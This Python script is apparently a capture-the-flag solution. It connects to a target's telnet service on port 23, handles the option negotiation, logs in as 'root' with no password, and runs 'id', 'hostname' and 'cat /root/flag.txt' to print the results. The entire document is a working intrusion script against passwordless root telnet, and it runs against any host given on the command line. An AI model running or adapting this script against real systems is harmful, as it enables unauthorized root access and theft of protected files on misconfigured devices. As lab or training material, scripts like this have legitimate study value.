import sys, socket, time

ip = sys.argv[1]
s = socket.create_connection((ip, 23), timeout=15)
s.settimeout(4)

def read_available():
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

def handle_iac(data):
    out = b""
    clean = b""
    i = 0
    while i < len(data):
        if data[i] == 0xff:  # IAC
            if i + 1 >= len(data):
                break
            cmd = data[i + 1]
            if cmd in (0xfb, 0xfd) and i + 2 < len(data):  # WILL / DO
                opt = data[i + 2]
                resp = 0xfe if cmd == 0xfb else 0xfc  # DONT / WONT
                out += bytes([0xff, resp, opt])
                i += 3
            elif cmd in (0xfc, 0xfe):  # WONT / DONT
                i += 3
            else:
                i += 2
        else:
            clean += bytes([data[i]])
            i += 1
    if out:
        s.sendall(out)
    return clean

text = b""
for _ in range(12):
    data = read_available()
    if not data:
        time.sleep(0.5)
        continue
    text += handle_iac(data)
    if b"login:" in text.lower():
        break

s.sendall(b"root\r\n")
time.sleep(1.5)
text += handle_iac(read_available())

for c in (b"id\r\n", b"hostname\r\n", b"cat /root/flag.txt\r\n"):
    s.sendall(c)
    time.sleep(1.5)
    text += handle_iac(read_available())

print(text.decode(errors="replace"))
